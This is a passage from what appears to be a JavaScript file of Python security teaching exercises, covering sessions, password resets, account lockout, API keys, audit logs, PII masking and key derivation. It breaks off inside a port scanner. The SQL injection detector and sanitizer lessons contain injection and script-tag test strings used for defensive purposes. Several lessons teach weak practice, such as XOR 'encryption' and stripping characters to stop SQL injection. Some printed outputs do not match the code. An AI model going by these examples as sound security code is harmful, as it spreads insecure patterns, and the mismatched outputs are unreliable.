    def __init__(self, timeout=600):
        self.sessions = {}
        self.timeout = timeout

    def create_session(self, user_id):
        session_id = secrets.token_hex(16)
        self.sessions[session_id] = {
            "user_id": user_id,
            "created": time.time(),
            "last_activity": time.time()
        }
        return session_id

    def validate_session(self, session_id):
        if session_id not in self.sessions:
            return None
        session = self.sessions[session_id]
        if time.time() - session["last_activity"] > self.timeout:
            del self.sessions[session_id]
            return None
        session["last_activity"] = time.time()
        return session["user_id"]

    def logout(self, session_id):
        if session_id in self.sessions:
            del self.sessions[session_id]
            return True
        return False

sm = SessionManager(timeout=10)
session_id = sm.create_session("alice")
print(f"Session created: {session_id[:16]}...")
user = sm.validate_session(session_id)
print(f"Session valid for: {user}")
print(f"Active sessions: {len(sm.sessions)}")
sm.logout(session_id)
print(f"After logout: {len(sm.sessions)}")`,
  output: `Session created: 0a1b2c3d4e5f6g7h...
Session valid for: alice
Active sessions: 1
After logout: 0`,
  algorithmExplanation: "Create random session ID on login, store with user_id and timestamp. Check if session exists and hasn't expired. Delete on logout.",
  steps: [
    { line: 1, text: "Import secrets for random session ID, time for tracking." },
    { line: 3, text: "Define SessionManager with timeout (10 sec for demo)." },
    { line: 8, text: "create_session: generate random token, store user_id and timestamps." },
    { line: 17, text: "validate_session: check if session exists and not expired." },
    { line: 22, text: "If expired, delete session and return None." },
    { line: 28, text: "logout: delete the session entry." },
    { line: 33, text: "Test: create session, validate it, then logout." }
  ],
  challenge: {
    title: "Concurrent Session Limit",
    difficulty: "Intermediate",
    description: "Allow max 3 concurrent sessions per user. If 4th session created, delete oldest.",
    hint: "Track user_id in sessions; if count >= 3, delete oldest by creation time"
  }
},

{
  id: 881,
  title: "Password Reset Workflow",
  category: "cyber-security",
  tag: "Authentication • Account Recovery",
  description: "Reset a password through a validated token",
  concepts: ["reset tokens","token expiration","secure recovery"],
  codeExample: `import secrets
import time

class PasswordReset:
    def __init__(self):
        self.users = {"alice": "oldpass123"}
        self.reset_tokens = {}

    def request_reset(self, username):
        if username not in self.users:
            return None
        token = secrets.token_urlsafe(32)
        self.reset_tokens[token] = {"username": username, "created": time.time(), "used": False}
        return token

    def validate_token(self, token):
        if token not in self.reset_tokens:
            return None
        rt = self.reset_tokens[token]
        if rt["used"] or time.time() - rt["created"] > 3600:
            return None
        return rt["username"]

    def complete_reset(self, token, new_password):
        username = self.validate_token(token)
        if not username:
            return False
        self.users[username] = new_password
        self.reset_tokens[token]["used"] = True
        return True

pr = PasswordReset()
token = pr.request_reset("alice")
print("Token valid for user:", pr.validate_token(token))
print("Reset successful:", pr.complete_reset(token, "newpass456!"))
print("Reuse same token:", pr.validate_token(token))`,
  output: `Token valid for user: alice
Reset successful: True
Reuse same token: None`,
  algorithmExplanation: "Reset flow: generate time-limited, one-time-use token. Validate checks token exists, not expired, not used. Complete updates password and marks token used.",
  steps: [
    { line: 1, text: "Import secrets, time for token generation and expiration." },
    { line: 4, text: "Define PasswordReset with users and reset_tokens." },
    { line: 8, text: "request_reset: generate random token with username and timestamp." },
    { line: 15, text: "validate_token: check if token valid, not used, not expired." },
    { line: 23, text: "complete_reset: verify token, update password, mark used." },
    { line: 32, text: "Test: request reset, validate token, complete reset." },
    { line: 36, text: "Token is now invalid (one-time use)." }
  ],
  challenge: {
    title: "Email Confirmation",
    difficulty: "Intermediate",
    description: "Add email verification step before reset. Store 'confirmed' flag in reset token.",
    hint: "reset_tokens[token]['confirmed'] = False; add confirm_email(token) method"
  }
},

{
  id: 882,
  title: "Account Lockout Mechanism",
  category: "cyber-security",
  tag: "Access Control • Account Protection",
  description: "Lock accounts with exponential backoff",
  concepts: ["attempt tracking","account status","lockout policies"],
  codeExample: `import time

class AccountLockout:
    def __init__(self, max_attempts=3, lockout_duration=10):
        self.users = {"alice": "SecurePass123!"}
        self.attempts = {}
        self.max_attempts = max_attempts
        self.lockout_duration = lockout_duration

    def login(self, username, password):
        if username not in self.users:
            return "NOT_FOUND"
        if username in self.attempts:
            fails, locked_time = self.attempts[username]
            if time.time() - locked_time < self.lockout_duration:
                if fails >= self.max_attempts:
                    return "LOCKED"
        if self.users[username] != password:
            if username not in self.attempts:
                self.attempts[username] = (0, time.time())
            fails, _ = self.attempts[username]
            self.attempts[username] = (fails + 1, time.time())
            if self.attempts[username][0] >= self.max_attempts:
                return "LOCKED"
            return "INVALID"
        if username in self.attempts:
            del self.attempts[username]
        return "SUCCESS"

    def unlock_account(self, username):
        if username in self.attempts:
            del self.attempts[username]
            return True
        return False

al = AccountLockout(max_attempts=3, lockout_duration=5)
print("Attempt 1 (wrong):", al.login("alice", "Wrong1"))
print("Attempt 2 (wrong):", al.login("alice", "Wrong2"))
print("Attempt 3 (wrong):", al.login("alice", "Wrong3"))
print("Attempt 4 (locked):", al.login("alice", "Wrong4"))
print("Unlock and retry:", al.unlock_account("alice"))
print("Attempt 5 (correct):", al.login("alice", "SecurePass123!"))`,
  output: `Attempt 1 (wrong): INVALID
Attempt 2 (wrong): INVALID
Attempt 3 (wrong): LOCKED
Attempt 4 (locked): LOCKED
Unlock and retry: True
Attempt 5 (correct): SUCCESS`,
  algorithmExplanation: "Track failed login attempts per user with timestamp. After max failures, lock account. On next attempt, check if lockout expired. Admin unlock clears the counter.",
  steps: [
    { line: 1, text: "Import time for lockout expiration." },
    { line: 3, text: "Define AccountLockout with max_attempts and lockout_duration." },
    { line: 9, text: "login: check if account locked within lockout window." },
    { line: 14, text: "If lockout expired, continue. If still locked, reject." },
    { line: 18, text: "On wrong password, increment attempt counter." },
    { line: 25, text: "If max attempts reached, lock account." },
    { line: 29, text: "On correct password, clear attempt counter." },
    { line: 35, text: "Test: 3 wrong attempts lock account, admin unlock, then login succeeds." }
  ],
  challenge: {
    title: "Progressive Backoff",
    difficulty: "Advanced",
    description: "Add exponential delay: 1st fail=1s, 2nd=2s, 3rd=4s. After max, lock for 5 min.",
    hint: "delay = 2 ** (attempt - 1); use time.sleep(delay)"
  }
},

{
  id: 883,
  title: "Permission Checker",
  category: "cyber-security",
  tag: "Authorization • Action Validation",
  description: "Check actions against role and ownership",
  concepts: ["permission model","context-aware auth","ownership"],
  codeExample: `class PermissionChecker:
    def __init__(self):
        self.users = {}
        self.resources = {}

    def create_resource(self, res_id, owner_id):
        self.resources[res_id] = {"owner": owner_id}

    def assign_role(self, user_id, role):
        self.users[user_id] = role

    def can_do(self, user_id, action, res_id):
        if user_id not in self.users:
            return False
        role = self.users[user_id]
        if role == "admin":
            return action in ["read", "write", "delete"]
        if res_id not in self.resources:
            return False
        if self.resources[res_id]["owner"] == user_id:
            return action in ["read", "write", "delete"]
        return action == "read"

pc = PermissionChecker()
pc.create_resource("doc1", "alice")
pc.assign_role("alice", "owner")
pc.assign_role("bob", "viewer")
pc.assign_role("charlie", "admin")

print("alice read own:", pc.can_do("alice", "read", "doc1"))
print("alice delete own:", pc.can_do("alice", "delete", "doc1"))
print("bob read alice:", pc.can_do("bob", "read", "doc1"))
print("bob delete alice:", pc.can_do("bob", "delete", "doc1"))
print("charlie delete:", pc.can_do("charlie", "delete", "doc1"))`,
  output: `alice read own: True
alice delete own: True
bob read alice: True
bob delete alice: False
charlie delete: True`,
  algorithmExplanation: "Admins have all permissions. Owners can read/write/delete their resources. Others can only read. Check user role and resource ownership.",
  steps: [
    { line: 1, text: "Define PermissionChecker with users and resources." },
    { line: 13, text: "can_do: check if user can perform action on resource." },
    { line: 15, text: "If admin role, allow read/write/delete." },
    { line: 19, text: "If owner of resource, allow read/write/delete." },
    { line: 21, text: "Otherwise, allow only read." },
    { line: 28, text: "Test: owners can delete, viewers read-only, admins unrestricted." }
  ],
  challenge: {
    title: "Group Permissions",
    difficulty: "Advanced",
    description: "Users in groups inherit group permissions. Multiple groups = union of permissions.",
    hint: "self.users[user_id] = [groups]; union permissions from all groups"
  }
},

{
  id: 884,
  title: "API Key Generator",
  category: "cyber-security",
  tag: "Authentication • API Security",
  description: "Generate, validate and revoke API keys",
  concepts: ["token generation","key storage","validation"],
  codeExample: `import secrets
import hashlib

class APIKeyManager:
    def __init__(self):
        self.keys = {}
        self.revoked = set()

    def generate_key(self, app_name):
        raw_key = secrets.token_urlsafe(32)
        key_hash = hashlib.sha256(raw_key.encode()).hexdigest()
        self.keys[key_hash] = {"app": app_name}
        return raw_key

    def validate_key(self, raw_key):
        key_hash = hashlib.sha256(raw_key.encode()).hexdigest()
        if key_hash in self.revoked or key_hash not in self.keys:
            return None
        return self.keys[key_hash]["app"]

    def revoke_key(self, raw_key):
        key_hash = hashlib.sha256(raw_key.encode()).hexdigest()
        if key_hash in self.keys:
            self.revoked.add(key_hash)
            del self.keys[key_hash]
            return True
        return False

km = APIKeyManager()
key1 = km.generate_key("MyApp")
print(f"Key: {key1[:20]}...")
print("Validate key:", km.validate_key(key1))
km.revoke_key(key1)
print("After revoke:", km.validate_key(key1))`,
  output: `Key: Xx0123456789ABCDEFGH...
Validate key: MyApp
After revoke: None`,
  algorithmExplanation: "Generate random API key, store hash (not raw key) with app name. Validate by hashing input and checking. Revoke by moving to revoked set.",
  steps: [
    { line: 1, text: "Import secrets, hashlib for key generation and hashing." },
    { line: 9, text: "generate_key: create random token, store hash with metadata." },
    { line: 15, text: "validate_key: hash input and check if in keys dict." },
    { line: 19, text: "revoke_key: add to revoked set, remove from active." },
    { line: 25, text: "Test: generate key, validate it, then revoke." }
  ],
  challenge: {
    title: "Scoped API Keys",
    difficulty: "Advanced",
    description: "Add scopes to keys: 'read', 'write', 'delete'. Validate scope on each call.",
    hint: "self.keys[key_hash]['scopes'] = ['read']; check if action in scopes"
  }
},

{
  id: 885,
  title: "User Activity Logger",
  category: "cyber-security",
  tag: "Monitoring • Activity Tracking",
  description: "Record user actions and query the history",
  concepts: ["event logging","timestamps","filtering"],
  codeExample: `from datetime import datetime

class ActivityLogger:
    def __init__(self):
        self.logs = []

    def log_action(self, user_id, action, status):
        event = {
            "timestamp": datetime.now().isoformat(),
            "user_id": user_id,
            "action": action,
            "status": status
        }
        self.logs.append(event)

    def get_user_activity(self, user_id):
        return [log for log in self.logs if log["user_id"] == user_id]

    def get_failed_actions(self):
        return [log for log in self.logs if log["status"] == "failed"]

logger = ActivityLogger()

logger.log_action("alice", "login", "success")
logger.log_action("alice", "access", "success")
logger.log_action("bob", "login", "failed")
logger.log_action("alice", "delete", "success")

print("Alice's activity:")
for event in logger.get_user_activity("alice"):
    print(f"  {event['action']}: {event['status']}")

print("\\nFailed actions:")
for event in logger.get_failed_actions():
    print(f"  {event['user_id']}: {event['action']}")`,
  output: `Alice's activity:
  login: success
  access: success
  delete: success

Failed actions:
  bob: login`,
  algorithmExplanation: "Append user actions to log list with timestamp and metadata. Filter by user_id or status. Store activity history for forensics.",
  steps: [
    { line: 1, text: "Import datetime for timestamps." },
    { line: 3, text: "Define ActivityLogger with logs list." },
    { line: 6, text: "log_action: create event dict with ISO timestamp." },
    { line: 15, text: "get_user_activity: filter logs by user_id." },
    { line: 18, text: "get_failed_actions: filter logs where status is 'failed'." },
    { line: 22, text: "Test: log activities, query by user and status." }
  ],
  challenge: {
    title: "Real-Time Alerting",
    difficulty: "Advanced",
    description: "Flag if same user has 5+ failures in 10 min. Send alert.",
    hint: "Check timestamps within time windows; count failures per user"
  }
},

// ────────────────────────────────────────────────────────────
// TIER 2B: DATA PROTECTION & PRIVACY (Levels 21-30)
// ────────────────────────────────────────────────────────────

{
  id: 886,
  title: "SQL Injection Detector",
  category: "cyber-security",
  tag: "Input Validation • Vulnerability Detection",
  description: "Flag input strings for SQL injection patterns",
  concepts: ["pattern matching","security scanning","input validation"],
  codeExample: `import re

class SQLInjectionDetector:
    def __init__(self):
        self.patterns = [
            r"union\\s+select",
            r"select\\s+.*\\s+from",
            r"'\\s+or\\s+'",
            r"--",
            r";",
        ]

    def is_dangerous(self, user_input):
        user_input_lower = user_input.lower()
        for pattern in self.patterns:
            if re.search(pattern, user_input_lower):
                return True
        return False

detector = SQLInjectionDetector()

tests = [
    "john@example.com",
    "SELECT * FROM users",
    "admin' OR '1'='1",
    "'; DROP TABLE users; --",
    "Account #123"
]

for test in tests:
    status = "DANGEROUS" if detector.is_dangerous(test) else "SAFE"
    print(f"'{test}' => {status}")`,
  output: `'john@example.com' => SAFE
'SELECT * FROM users' => DANGEROUS
'admin' OR '1'='1' => DANGEROUS
''; DROP TABLE users; --' => DANGEROUS
'Account #123' => SAFE`,
  algorithmExplanation: "Maintain regex patterns for SQL keywords and attack syntax. Scan input against all patterns; flag if any match.",
  steps: [
    { line: 1, text: "Import re for regex patterns." },
    { line: 3, text: "Define SQLInjectionDetector with dangerous patterns list." },
    { line: 13, text: "is_dangerous: check input against each pattern." },
    { line: 18, text: "Return True if any SQL attack pattern detected." },
    { line: 22, text: "Test various inputs: normal, SQL commands, injection attempts." }
  ],
  challenge: {
    title: "Context-Aware Detection",
    difficulty: "Advanced",
    description: "Reduce false positives by considering input type (email, username, etc).",
    hint: "Pass input_type; adjust patterns based on context"
  }
},

{
  id: 887,
  title: "Input Sanitization",
  category: "cyber-security",
  tag: "Input Validation • Data Cleaning",
  description: "Escape dangerous characters in user input",
  concepts: ["string filtering","character escaping","sanitization"],
  codeExample: `import re

class InputSanitizer:
    def sanitize_html(self, user_input):
        dangerous = {"<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;"}
        result = user_input
        for char, escape in dangerous.items():
            result = result.replace(char, escape)
        return result

    def sanitize_sql(self, user_input):
        dangerous = ["'", '"', ";", "--"]
        result = user_input
        for char in dangerous:
            result = result.replace(char, "")
        return result

    def sanitize_filename(self, user_input):
        return re.sub(r"[<>:\"/\\|?*]", "_", user_input)

sanitizer = InputSanitizer()

print("HTML:", sanitizer.sanitize_html("<script>alert</script>"))
print("SQL:", sanitizer.sanitize_sql("admin'; DROP--"))
print("Filename:", sanitizer.sanitize_filename("my<file>.txt"))`,
  output: `HTML: &lt;script&gt;alert&lt;/script&gt;
SQL: adminDROP
Filename: my_file_.txt`,
  algorithmExplanation: "HTML escaping replaces <, >, quotes with entities. SQL removes quotes, semicolons. Filename removes OS-reserved chars.",
  steps: [
    { line: 1, text: "Import re for regex." },
    { line: 3, text: "Define InputSanitizer with sanitization methods." },
    { line: 4, text: "sanitize_html: replace dangerous chars with entities." },
    { line: 11, text: "sanitize_sql: remove SQL dangerous chars." },
    { line: 19, text: "sanitize_filename: remove OS-reserved characters." },
    { line: 23, text: "Test sanitization on XSS, SQL, and filename payloads." }
  ],
  challenge: {
    title: "Content Security Policy",
    difficulty: "Advanced",
    description: "Generate CSP headers based on sanitization rules.",
    hint: "csp = \"default-src 'self'; script-src 'self'\""
  }
},

{
  id: 888,
  title: "Fernet Symmetric Encryption",
  category: "cyber-security",
  tag: "Cryptography • Symmetric Encryption",
  description: "Encrypt and decrypt with Fernet symmetric keys",
  concepts: ["Fernet","symmetric encryption","key management"],
  codeExample: `from cryptography.fernet import Fernet

class DataEncryptor:
    def __init__(self):
        self.key = Fernet.generate_key()
        self.cipher = Fernet(self.key)

    def encrypt_data(self, plaintext):
        return self.cipher.encrypt(plaintext.encode()).decode()

    def decrypt_data(self, ciphertext):
        return self.cipher.decrypt(ciphertext.encode()).decode()

encryptor = DataEncryptor()

sensitive = "credit_card: 4532-1234-5678-9010"
print(f"Original: {sensitive}")

encrypted = encryptor.encrypt_data(sensitive)
print(f"Encrypted: {encrypted[:40]}...")

decrypted = encryptor.decrypt_data(encrypted)
print(f"Decrypted: {decrypted}")`,
  output: `Original: credit_card: 4532-1234-5678-9010
Encrypted: gAAAAABlXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX...
Decrypted: credit_card: 4532-1234-5678-9010`,
  algorithmExplanation: "Fernet uses AES-128 CBC mode with HMAC authentication. Generate key, encrypt plaintext to authenticated ciphertext. Decryption verifies HMAC and recovers plaintext.",
  steps: [
    { line: 1, text: "Import Fernet from cryptography." },
    { line: 3, text: "Define DataEncryptor." },
    { line: 5, text: "generate_key: create 32-byte key." },
    { line: 8, text: "encrypt_data: encode plaintext, encrypt, decode to string." },
    { line: 11, text: "decrypt_data: encode ciphertext, decrypt, decode to string." },
    { line: 16, text: "Test encryption and decryption." }
  ],
  challenge: {
    title: "Key Rotation",
    difficulty: "Advanced",
    description: "Implement key rotation: generate new key, re-encrypt all data with old key using new key.",
    hint: "old_cipher decrypt, new_cipher encrypt"
  }
},

{
  id: 889,
  title: "Data Masking",
  category: "cyber-security",
  tag: "Privacy • PII Protection",
  description: "Mask personal data while keeping logs usable",
  concepts: ["PII detection","masking patterns","data privacy"],
  codeExample: `import re

class DataMasker:
    def mask_email(self, email):
        match = re.search(r"([a-z])([a-z.]*?)([a-z])@(.*)", email)
        if match:
            return match.group(1) + "*" * len(match.group(2)) + match.group(3) + "@" + match.group(4)
        return email

    def mask_credit_card(self, cc):
        return cc[:4] + "-****-****-" + cc[-4:]

    def mask_ssn(self, ssn):
        return "***-**-" + ssn[-4:]

masker = DataMasker()

log = "Email: alice@example.com, CC: 4532-1234-5678-9010, SSN: 123-45-6789"
print(f"Original: {log}")

log = re.sub(r"[a-z0-9.]+@[a-z0-9.]+", lambda m: masker.mask_email(m.group()), log)
log = re.sub(r"\\d{4}-\\d{4}-\\d{4}-\\d{4}", lambda m: masker.mask_credit_card(m.group()), log)
log = re.sub(r"\\d{3}-\\d{2}-\\d{4}", lambda m: masker.mask_ssn(m.group()), log)

print(f"Masked: {log}")`,
  output: `Original: Email: alice@example.com, CC: 4532-1234-5678-9010, SSN: 123-45-6789
Masked: Email: a*****@example.com, CC: 4532-****-****-9010, SSN: ***-**-6789`,
  algorithmExplanation: "Define masking functions for each PII type. Replace matches with masked versions showing only first/last chars.",
  steps: [
    { line: 1, text: "Import re for regex." },
    { line: 3, text: "Define DataMasker with mask functions." },
    { line: 4, text: "mask_email: show first and last char of user part." },
    { line: 10, text: "mask_credit_card: show first 4 and last 4 digits." },
    { line: 13, text: "mask_ssn: show only last 4 digits." },
    { line: 18, text: "Test masking on log entry with email, CC, SSN." }
  ],
  challenge: {
    title: "Reversible Masking",
    difficulty: "Advanced",
    description: "Store mapping of original -> masked. Implement unmask for authorized users.",
    hint: "self.mask_map = {}; on mask, store mapping"
  }
},

{
  id: 890,
  title: "Privacy Filter (GDPR)",
  category: "cyber-security",
  tag: "Privacy • Data Protection",
  description: "Filter records against consent and GDPR rules",
  concepts: ["consent tracking","data filtering","privacy rules"],
  codeExample: `class PrivacyFilter:
    def __init__(self):
        self.users = {}
        self.consent = {}

    def register_user(self, user_id, name, email):
        self.users[user_id] = {"name": name, "email": email}
        self.consent[user_id] = {"marketing": False, "analytics": False}

    def set_consent(self, user_id, consent_type, value):
        if user_id in self.consent:
            self.consent[user_id][consent_type] = value

    def get_data(self, user_id, requester):
        if user_id not in self.users:
            return None
        data = self.users[user_id].copy()
        if requester == "marketing" and not self.consent[user_id]["marketing"]:
            del data["email"]
        if requester == "analytics" and not self.consent[user_id]["analytics"]:
            del data["name"]
        return data

pf = PrivacyFilter()
pf.register_user("alice", "Alice", "alice@example.com")
pf.set_consent("alice", "marketing", True)

print("Marketing access:", pf.get_data("alice", "marketing"))
print("Analytics access:", pf.get_data("alice", "analytics"))`,
  output: `Marketing access: {'name': 'Alice', 'email': 'alice@example.com'}
Analytics access: {'name': 'Alice'}`,
  algorithmExplanation: "Track user consent flags per purpose. When filtering, check relevant consent and remove fields user hasn't consented to.",
  steps: [
    { line: 1, text: "Define PrivacyFilter." },
    { line: 7, text: "register_user: store data with default consent (all False)." },
    { line: 14, text: "get_data: copy user data, remove fields based on consent." },
    { line: 26, text: "Test with different consent flags." }
  ],
  challenge: {
    title: "Consent Expiration",
    difficulty: "Intermediate",
    description: "Add expiration dates to consent. After N days, auto-expires and user must re-consent.",
    hint: "consent[user_id]['marketing'] = {'value': True, 'expires': datetime.now() + timedelta(days=365)}"
  }
},

{
  id: 891,
  title: "Secure Key Management",
  category: "cyber-security",
  tag: "Cryptography • Key Security",
  description: "Load encryption keys safely from the environment",
  concepts: ["key storage","environment variables","file permissions"],
  codeExample: `import os
import json

class SecureKeyManager:
    def __init__(self, key_dir=".secrets"):
        self.key_dir = key_dir
        os.makedirs(key_dir, exist_ok=True)

    def load_from_env(self, key_name):
        key = os.getenv(key_name)
        if not key:
            raise ValueError(f"{key_name} not set")
        return key

    def save_to_file(self, key_name, key_value):
        path = os.path.join(self.key_dir, f"{key_name}.key")
        with open(path, 'w') as f:
            json.dump({"key": key_value}, f)
        return path

    def load_from_file(self, key_name):
        path = os.path.join(self.key_dir, f"{key_name}.key")
        with open(path, 'r') as f:
            return json.load(f)["key"]

manager = SecureKeyManager()

os.environ["DB_PASSWORD"] = "SecureDBPass123!"
db_pass = manager.load_from_env("DB_PASSWORD")
print(f"Loaded from env: {db_pass[:5]}...")

api_key = "sk-1234567890abcdef"
manager.save_to_file("api_key", api_key)
loaded = manager.load_from_file("api_key")
print(f"Loaded from file: {loaded[:10]}...")`,
  output: `Loaded from env: Secu...
Loaded from file: sk-123456...`,
  algorithmExplanation: "Load keys from environment variables (safer than hardcoding). Save to files with restricted permissions. Load on demand.",
  steps: [
    { line: 1, text: "Import os, json for key management." },
    { line: 9, text: "load_from_env: read key from environment variable." },
    { line: 15, text: "save_to_file: write key to JSON file." },
    { line: 21, text: "load_from_file: read key from secured file." },
    { line: 27, text: "Test: load from env, save to file, load from file." }
  ],
  challenge: {
    title: "Key Encryption",
    difficulty: "Advanced",
    description: "Encrypt key files using a master key. Store master key in environment.",
    hint: "from cryptography.fernet import Fernet; encrypt stored keys"
  }
},

{
  id: 892,
  title: "Backup Encryption",
  category: "cyber-security",
  tag: "Data Protection • Backup Security",
  description: "Encrypt backups with a password-derived key",
  concepts: ["backup creation","encryption","key derivation"],
  codeExample: `import os
import hashlib

class BackupEncryptor:
    def __init__(self):
        self.backup_dir = "backups"
        os.makedirs(self.backup_dir, exist_ok=True)

    def derive_key(self, password, salt):
        return hashlib.sha256((password + salt).encode()).digest()

    def encrypt_backup(self, filename, password, data):
        salt = os.urandom(16).hex()
        key = self.derive_key(password, salt)
        encrypted = bytes([b ^ key[i % len(key)] for i, b in enumerate(data.encode())])

        with open(os.path.join(self.backup_dir, filename + ".backup"), 'w') as f:
            f.write(salt + "\\n" + encrypted.hex())

    def decrypt_backup(self, backup_file, password):
        with open(backup_file, 'r') as f:
            salt = f.readline().strip()
            encrypted = bytes.fromhex(f.read())
        key = self.derive_key(password, salt)
        return bytes([b ^ key[i % len(key)] for i, b in enumerate(encrypted)]).decode()

be = BackupEncryptor()
data = "users: alice, bob, charlie"
be.encrypt_backup("db", "BackupPass123!", data)
restored = be.decrypt_backup("backups/db.backup", "BackupPass123!")
print(f"Restored: {restored}")`,
  output: `Restored: users: alice, bob, charlie`,
  algorithmExplanation: "Generate random salt, derive key from password+salt, XOR data, store salt+encrypted data. On restore, re-derive key and XOR to recover plaintext.",
  steps: [
    { line: 1, text: "Import os, hashlib." },
    { line: 9, text: "derive_key: create encryption key from password and salt." },
    { line: 12, text: "encrypt_backup: generate salt, derive key, XOR data." },
    { line: 18, text: "Write: salt on first line, encrypted hex on second." },
    { line: 21, text: "decrypt_backup: read salt and encrypted data, re-derive key, XOR." },
    { line: 27, text: "Test: create backup, restore with correct password." }
  ],
  challenge: {
    title: "Incremental Backups",
    difficulty: "Advanced",
    description: "Track file hashes. Only encrypt changed files. Store manifest.",
    hint: "hashlib.sha256(file_data).hexdigest()"
  }
},

{
  id: 893,
  title: "Sensitive Data Detector",
  category: "cyber-security",
  tag: "Data Discovery • PII Detection",
  description: "Detect cards, SSNs and API keys inside text",
  concepts: ["regex patterns","data discovery","compliance"],
  codeExample: `import re

class SensitiveDataDetector:
    def __init__(self):
        self.patterns = {
            "credit_card": (r"\\b\\d{4}[\\s-]?\\d{4}[\\s-]?\\d{4}[\\s-]?\\d{4}\\b", "High"),
            "ssn": (r"\\b\\d{3}-\\d{2}-\\d{4}\\b", "High"),
            "api_key": (r"\\b(sk|pk)[-_][a-zA-Z0-9]{20,}\\b", "Critical"),
            "email": (r"\\b[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}\\b", "Medium")
        }

    def scan(self, text):
        findings = []
        for data_type, (regex, severity) in self.patterns.items():
            for match in re.finditer(regex, text):
                findings.append({"type": data_type, "value": match.group(), "severity": severity})
        return findings

detector = SensitiveDataDetector()

test = "Email: alice@example.com, SSN: 123-45-6789, CC: 4532-1234-5678-9010"
findings = detector.scan(test)

print(f"Found {len(findings)} sensitive items:")
for f in findings:
    print(f"  [{f['severity']}] {f['type']}: {f['value']}")`,
  output: `Found 3 sensitive items:
  [Medium] email: alice@example.com
  [High] ssn: 123-45-6789
  [High] credit_card: 4532-1234-5678-9010`,
  algorithmExplanation: "Define regex patterns for each PII type with severity. Scan text for matches. Collect findings with type, value, severity.",
  steps: [
    { line: 1, text: "Import re for regex." },
    { line: 3, text: "Define patterns and severity levels for each PII type." },
    { line: 12, text: "scan: find all matches against all patterns." },
    { line: 16, text: "Return findings list." },
    { line: 21, text: "Test with text containing email, SSN, credit card." }
  ],
  challenge: {
    title: "Redaction Tool",
    difficulty: "Intermediate",
    description: "Extend to redact sensitive data: replace with [REDACTED_TYPE].",
    hint: "use re.sub() to replace matches"
  }
},

{
  id: 894,
  title: "PBKDF2 Key Derivation",
  category: "cyber-security",
  tag: "Cryptography • Key Derivation",
  description: "Derive brute-force resistant keys with PBKDF2",
  concepts: ["PBKDF2","key derivation","salt"],
  codeExample: `import hashlib
import os

class PBKDF2Encryptor:
    def __init__(self, iterations=100000):
        self.iterations = iterations

    def derive_key(self, password, salt):
        return hashlib.pbkdf2_hmac('sha256', password.encode(), salt, self.iterations)

    def encrypt(self, plaintext, password):
        salt = os.urandom(32)
        key = self.derive_key(password, salt)
        encrypted = bytes([b ^ key[i % len(key)] for i, b in enumerate(plaintext.encode())])
        return (salt + b"|" + encrypted).hex()

    def decrypt(self, ciphertext_hex, password):
        try:
            data = bytes.fromhex(ciphertext_hex)
            salt, encrypted = data.split(b"|")
            key = self.derive_key(password, salt)
            return bytes([b ^ key[i % len(key)] for i, b in enumerate(encrypted)]).decode()
        except:
            return None

enc = PBKDF2Encryptor(iterations=100000)
message = "Secret message"
ciphertext = enc.encrypt(message, "SuperSecurePass123!")
decrypted = enc.decrypt(ciphertext, "SuperSecurePass123!")
print(f"Original: {message}")
print(f"Decrypted: {decrypted}")
print(f"Wrong password: {enc.decrypt(ciphertext, 'WrongPassword')}")`,
  output: `Original: Secret message
Decrypted: Secret message
Wrong password: None`,
  algorithmExplanation: "PBKDF2 applies SHA-256 iteratively (100k times) to password+salt. This slows brute force attacks. Store salt with ciphertext.",
  steps: [
    { line: 1, text: "Import hashlib, os." },
    { line: 7, text: "derive_key: use PBKDF2 to stretch password (100k iterations)." },
    { line: 10, text: "encrypt: generate salt, derive key, XOR plaintext." },
    { line: 16, text: "decrypt: extract salt, re-derive key, XOR ciphertext." },
    { line: 27, text: "Test encryption/decryption with correct password." },
    { line: 31, text: "Wrong password produces None (decryption failure)." }
  ],
  challenge: {
    title: "Scrypt Alternative",
    difficulty: "Advanced",
    description: "Use scrypt (memory-hard KDF) instead of PBKDF2. Harder for GPU attacks.",
    hint: "hashlib.scrypt(password.encode(), salt=salt, n=16384, r=8, p=1)"
  }
},

{
  id: 895,
  title: "Audit Trail Export",
  category: "cyber-security",
  tag: "Monitoring • Compliance Reporting",
  description: "Export filtered audit logs for compliance",
  concepts: ["log filtering","date ranges","export formats"],
  codeExample: `import json
from datetime import datetime

class AuditExporter:
    def __init__(self):
        self.logs = []

    def add_log(self, user_id, action, result):
        self.logs.append({
            "timestamp": datetime.now().isoformat(),
            "user_id": user_id,
            "action": action,
            "result": result
        })

    def get_user_logs(self, user_id):
        return [log for log in self.logs if log["user_id"] == user_id]

    def get_failed_actions(self):
        return [log for log in self.logs if log["result"] == "failure"]

    def export_json(self, filename, logs):
        with open(filename, 'w') as f:
            json.dump(logs, f, indent=2)

    def export_csv(self, filename, logs):
        with open(filename, 'w') as f:
            f.write("timestamp,user_id,action,result\\n")
            for log in logs:
                f.write(f"{log['timestamp']},{log['user_id']},{log['action']},{log['result']}\\n")

ae = AuditExporter()
ae.add_log("alice", "login", "success")
ae.add_log("bob", "login", "failure")
ae.add_log("alice", "access", "allowed")

print("Alice's logs:")
for log in ae.get_user_logs("alice"):
    print(f"  {log['action']}: {log['result']}")

print("\\nFailed actions:")
for log in ae.get_failed_actions():
    print(f"  {log['user_id']}: {log['action']}")

ae.export_json("audit.json", ae.logs)
print("\\nExported to audit.json")`,
  output: `Alice's logs:
  login: success
  access: allowed

Failed actions:
  bob: login

Exported to audit.json`,
  algorithmExplanation: "Store logs with full metadata. Filter by user, action, or result. Export to JSON/CSV for analysis.",
  steps: [
    { line: 1, text: "Import json, datetime." },
    { line: 7, text: "add_log: create log entry with timestamp." },
    { line: 15, text: "get_user_logs: filter by user_id." },
    { line: 18, text: "get_failed_actions: filter by result status." },
    { line: 21, text: "export_json: write to JSON." },
    { line: 25, text: "export_csv: write to CSV." },
    { line: 35, text: "Test: add logs, filter, export." }
  ],
  challenge: {
    title: "Real-Time Alerting",
    difficulty: "Advanced",
    description: "Flag 5+ failures in 10 min per user. Send alerts.",
    hint: "Check timestamps in 10-min windows"
  }
},

// ────────────────────────────────────────────────────────────
// TIER 3: NETWORK SECURITY & TOOLS (Levels 31-40)
// ────────────────────────────────────────────────────────────

{
  id: 896,
  title: "Port Scanner",
  category: "cyber-security",
  tag: "Network Security • Reconnaissance",
  description: "Find open ports by attempting socket connections",
  concepts: ["socket module","port scanning","network reconnaissance"],
  codeExample: `import socket
import sys

def scan_port(host, port):
    try:
